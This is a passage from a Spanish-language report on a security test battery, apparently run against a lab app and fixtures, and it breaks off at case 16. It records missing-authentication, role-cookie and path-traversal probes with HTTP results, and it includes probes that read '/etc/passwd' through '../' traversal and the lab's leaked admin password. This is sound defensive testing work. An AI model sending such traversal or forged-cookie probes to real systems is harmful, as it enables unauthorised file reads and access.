# Batería de 50 casos: datos completos por test

## 1. XT-A-L1-01-users-accept-html
- Nombre: [A] users-accept-html
- Nivel: L1 | Grupo: lab | CWE: CWE-306 | Fuente: HTTP_RESPONSE
- Endpoint: /api/users | Método del caso: GET
- Regla: Endpoint protegido: rechazo sin credenciales
- Criterios: {"expected_http_status": [401, 403], "forbidden_content_patterns": ["\"password\""], "required_content_patterns": [], "forbidden_json_fields": ["password"], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "headers": {"Accept": "text/html"}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [401, 403]; Patrón prohibido detectado en respuesta: '"password"'
  - Intento p: HTTP=200 ms=18.28 control=CONTROL_FALLIDO canario=None
    - Evidencia: [
  {"id":1,"username":"admin","password":"P@ssw0rd123!","email":"admin@company.c
    - Nota: Código HTTP recibido 200 no coincide con esperado [401, 403]; Patrón prohibido detectado en respuesta: '"password"'
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [401, 403]; Patrón prohibido detectado en respuesta: '"password"'
  - Intento p: HTTP=200 ms=19.09 control=CONTROL_FALLIDO canario=None
    - Evidencia: [
  {"id":1,"username":"admin","password":"P@ssw0rd123!","email":"admin@company.c
    - Nota: Código HTTP recibido 200 no coincide con esperado [401, 403]; Patrón prohibido detectado en respuesta: '"password"'
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [401, 403]; Patrón prohibido detectado en respuesta: '"password"'
  - Intento p: HTTP=200 ms=21.71 control=CONTROL_FALLIDO canario=None
    - Evidencia: [
  {"id":1,"username":"admin","password":"P@ssw0rd123!","email":"admin@company.c
    - Nota: Código HTTP recibido 200 no coincide con esperado [401, 403]; Patrón prohibido detectado en respuesta: '"password"'

## 2. XT-A-L1-02-users-post-method
- Nombre: [A] users-post-method
- Nivel: L1 | Grupo: lab | CWE: CWE-306 | Fuente: HTTP_RESPONSE
- Endpoint: /api/users | Método del caso: POST
- Regla: Endpoint protegido: rechazo sin credenciales
- Criterios: {"expected_http_status": [401, 403, 405], "forbidden_content_patterns": ["\"password\""], "required_content_patterns": [], "forbidden_json_fields": ["password"], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "POST", "data": {"x": "1"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=405 ms=2.02 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 405 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=405 ms=3.88 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 405 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=405 ms=2.0 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 405 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 3. XT-A-L1-03-admin-role-user
- Nombre: [A] admin-role-user
- Nivel: L1 | Grupo: lab | CWE: CWE-285 | Fuente: HTTP_RESPONSE
- Endpoint: /admin | Método del caso: GET
- Regla: Endpoint protegido: rechazo sin credenciales
- Criterios: {"expected_http_status": [302, 401, 403], "forbidden_content_patterns": ["\"password\""], "required_content_patterns": [], "forbidden_json_fields": ["password"], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "cookies": {"session_user": "bob", "session_role": "User"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=42.3 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=46.85 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=43.39 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 4. XT-A-L1-04-admin-role-lowercase
- Nombre: [A] admin-role-lowercase
- Nivel: L1 | Grupo: lab | CWE: CWE-285 | Fuente: HTTP_RESPONSE
- Endpoint: /admin | Método del caso: GET
- Regla: Endpoint protegido: rechazo sin credenciales
- Criterios: {"expected_http_status": [302, 401, 403], "forbidden_content_patterns": ["\"password\""], "required_content_patterns": [], "forbidden_json_fields": ["password"], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "cookies": {"session_user": "admin", "session_role": "administrator"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=3.93 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=4.71 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=3.2 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 5. XT-B-L1-01-401-json
- Nombre: [B] 401-json
- Nivel: L1 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l1-401-json | Método del caso: GET
- Regla: Endpoint protegido: rechazo sin credenciales
- Criterios: {"expected_http_status": [401, 403], "forbidden_content_patterns": ["\"password\""], "required_content_patterns": [], "forbidden_json_fields": ["password"], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=401 ms=27.05 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 401 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=401 ms=20.23 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 401 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=401 ms=3.07 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 401 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 6. XT-B-L1-02-403-empty-body
- Nombre: [B] 403-empty-body
- Nivel: L1 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l1-403-empty | Método del caso: GET
- Regla: Endpoint protegido: rechazo sin credenciales
- Criterios: {"expected_http_status": [401, 403], "forbidden_content_patterns": ["\"password\""], "required_content_patterns": [], "forbidden_json_fields": ["password"], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=403 ms=1.31 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 403 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=403 ms=1.86 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 403 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=403 ms=1.62 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 403 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 7. XT-B-L1-03-302-redirect
- Nombre: [B] 302-redirect
- Nivel: L1 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l1-302-login | Método del caso: GET
- Regla: Endpoint protegido: rechazo sin credenciales
- Criterios: {"expected_http_status": [302, 401, 403], "forbidden_content_patterns": ["\"password\""], "required_content_patterns": [], "forbidden_json_fields": ["password"], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=1.52 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=2.17 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=2.6 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 8. XT-B-L1-04-200-login-page
- Nombre: [B] 200-login-page
- Nivel: L1 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l1-200-login-page | Método del caso: GET
- Regla: Endpoint protegido: rechazo sin credenciales
- Criterios: {"expected_http_status": [401, 403], "forbidden_content_patterns": ["\"password\""], "required_content_patterns": [], "forbidden_json_fields": ["password"], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [401, 403]
  - Intento p: HTTP=200 ms=0.98 control=CONTROL_FALLIDO canario=None
    - Evidencia: <html><body><h1>Iniciar sesiÃ³n</h1><form></form></body></html>
    - Nota: Código HTTP recibido 200 no coincide con esperado [401, 403]
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [401, 403]
  - Intento p: HTTP=200 ms=1.56 control=CONTROL_FALLIDO canario=None
    - Evidencia: <html><body><h1>Iniciar sesiÃ³n</h1><form></form></body></html>
    - Nota: Código HTTP recibido 200 no coincide con esperado [401, 403]
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [401, 403]
  - Intento p: HTTP=200 ms=1.92 control=CONTROL_FALLIDO canario=None
    - Evidencia: <html><body><h1>Iniciar sesiÃ³n</h1><form></form></body></html>
    - Nota: Código HTTP recibido 200 no coincide con esperado [401, 403]

## 9. XT-B-L1-05-200-users-leak
- Nombre: [B] 200-users-leak
- Nivel: L1 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l1-200-users-leak | Método del caso: GET
- Regla: Endpoint protegido: rechazo sin credenciales
- Criterios: {"expected_http_status": [401, 403], "forbidden_content_patterns": ["\"password\""], "required_content_patterns": [], "forbidden_json_fields": ["password"], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [401, 403]; Patrón prohibido detectado en respuesta: '"password"'; Campo prohibido expuesto en JSON: 'password'
  - Intento p: HTTP=200 ms=1.06 control=CONTROL_FALLIDO canario=None
    - Evidencia: [{"id":1,"username":"admin","password":"fixture-pass"}] | Clave sensible 'password' presente en $[0]
    - Nota: Código HTTP recibido 200 no coincide con esperado [401, 403]; Patrón prohibido detectado en respuesta: '"password"'; Campo prohibido expuesto en JSON: 'password'
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [401, 403]; Patrón prohibido detectado en respuesta: '"password"'; Campo prohibido expuesto en JSON: 'password'
  - Intento p: HTTP=200 ms=1.67 control=CONTROL_FALLIDO canario=None
    - Evidencia: [{"id":1,"username":"admin","password":"fixture-pass"}] | Clave sensible 'password' presente en $[0]
    - Nota: Código HTTP recibido 200 no coincide con esperado [401, 403]; Patrón prohibido detectado en respuesta: '"password"'; Campo prohibido expuesto en JSON: 'password'
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [401, 403]; Patrón prohibido detectado en respuesta: '"password"'; Campo prohibido expuesto en JSON: 'password'
  - Intento p: HTTP=200 ms=1.67 control=CONTROL_FALLIDO canario=None
    - Evidencia: [{"id":1,"username":"admin","password":"fixture-pass"}] | Clave sensible 'password' presente en $[0]
    - Nota: Código HTTP recibido 200 no coincide con esperado [401, 403]; Patrón prohibido detectado en respuesta: '"password"'; Campo prohibido expuesto en JSON: 'password'

## 10. XT-B-L1-06-401-nested-password
- Nombre: [B] 401-nested-password
- Nivel: L1 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l1-401-debug-leak | Método del caso: GET
- Regla: Endpoint protegido: rechazo sin credenciales
- Criterios: {"expected_http_status": [401, 403], "forbidden_content_patterns": ["\"password\""], "required_content_patterns": [], "forbidden_json_fields": ["password"], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Patrón prohibido detectado en respuesta: '"password"'; Campo prohibido expuesto en JSON: 'password'
  - Intento p: HTTP=401 ms=1.17 control=CONTROL_FALLIDO canario=None
    - Evidencia: {"error":"no","debug":{"user":{"password":"fixture-pass"}}} | Clave sensible 'password' presente en $.debug.user
    - Nota: Patrón prohibido detectado en respuesta: '"password"'; Campo prohibido expuesto en JSON: 'password'
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Patrón prohibido detectado en respuesta: '"password"'; Campo prohibido expuesto en JSON: 'password'
  - Intento p: HTTP=401 ms=1.93 control=CONTROL_FALLIDO canario=None
    - Evidencia: {"error":"no","debug":{"user":{"password":"fixture-pass"}}} | Clave sensible 'password' presente en $.debug.user
    - Nota: Patrón prohibido detectado en respuesta: '"password"'; Campo prohibido expuesto en JSON: 'password'
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Patrón prohibido detectado en respuesta: '"password"'; Campo prohibido expuesto en JSON: 'password'
  - Intento p: HTTP=401 ms=1.93 control=CONTROL_FALLIDO canario=None
    - Evidencia: {"error":"no","debug":{"user":{"password":"fixture-pass"}}} | Clave sensible 'password' presente en $.debug.user
    - Nota: Patrón prohibido detectado en respuesta: '"password"'; Campo prohibido expuesto en JSON: 'password'

## 11. XT-A-L2-01-view-etc-passwd
- Nombre: [A] view-etc-passwd
- Nivel: L2 | Grupo: lab | CWE: CWE-22 | Fuente: HTTP_RESPONSE
- Endpoint: /view | Método del caso: GET
- Regla: Entrada de ruta no debe leer archivos
- Criterios: {"expected_http_status": [400, 403, 404], "forbidden_content_patterns": ["root:x:0:0"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "params": {"file": "/etc/passwd"}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
  - Intento p: HTTP=200 ms=2.88 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemo
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
  - Intento p: HTTP=200 ms=4.39 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemo
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
  - Intento p: HTTP=200 ms=2.5 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemo
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'

## 12. XT-A-L2-02-view-traversal
- Nombre: [A] view-traversal
- Nivel: L2 | Grupo: lab | CWE: CWE-22 | Fuente: HTTP_RESPONSE
- Endpoint: /view | Método del caso: GET
- Regla: Entrada de ruta no debe leer archivos
- Criterios: {"expected_http_status": [400, 403, 404], "forbidden_content_patterns": ["root:x:0:0"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "params": {"file": "../../../../etc/passwd"}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
  - Intento p: HTTP=200 ms=2.33 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemo
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
  - Intento p: HTTP=200 ms=3.74 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemo
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
  - Intento p: HTTP=200 ms=2.54 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemo
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'

## 13. XT-A-L2-03-view-missing-file
- Nombre: [A] view-missing-file
- Nivel: L2 | Grupo: lab | CWE: CWE-22 | Fuente: HTTP_RESPONSE
- Endpoint: /view | Método del caso: GET
- Regla: Entrada de ruta no debe leer archivos
- Criterios: {"expected_http_status": [400, 403, 404], "forbidden_content_patterns": ["root:x:0:0"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "params": {"file": "/nonexistent/qa_marker"}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]
  - Intento p: HTTP=200 ms=2.48 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>Error: Could not find a part of the path '/nonexistent/qa_marker'.</pre>
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]
  - Intento p: HTTP=200 ms=3.18 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>Error: Could not find a part of the path '/nonexistent/qa_marker'.</pre>
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]
  - Intento p: HTTP=200 ms=2.34 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>Error: Could not find a part of the path '/nonexistent/qa_marker'.</pre>
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]

## 14. XT-A-L2-04-view-head-method
- Nombre: [A] view-head-method
- Nivel: L2 | Grupo: lab | CWE: CWE-22 | Fuente: HTTP_RESPONSE
- Endpoint: /view | Método del caso: HEAD
- Regla: Entrada de ruta no debe leer archivos
- Criterios: {"expected_http_status": [400, 403, 404, 405], "forbidden_content_patterns": ["root:x:0:0"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "HEAD", "params": {"file": "/etc/passwd"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=405 ms=1.59 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 405 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=405 ms=2.3 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 405 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=405 ms=2.19 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 405 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 15. XT-B-L2-01-400-clean
- Nombre: [B] 400-clean
- Nivel: L2 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l2-400-clean | Método del caso: GET
- Regla: Entrada de ruta no debe leer archivos
- Criterios: {"expected_http_status": [400, 403, 404], "forbidden_content_patterns": ["root:x:0:0"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=400 ms=1.24 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 400 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=400 ms=1.99 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 400 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=400 ms=1.97 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 400 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 16. XT-B-L2-02-404-clean
- Nombre: [B] 404-clean
- Nivel: L2 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l2-404-clean | Método del caso: GET
- Regla: Entrada de ruta no debe leer archivos
- Criterios: {"expected_http_status": [400, 403, 404], "forbidden_content_patterns": ["root:x:0:0"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
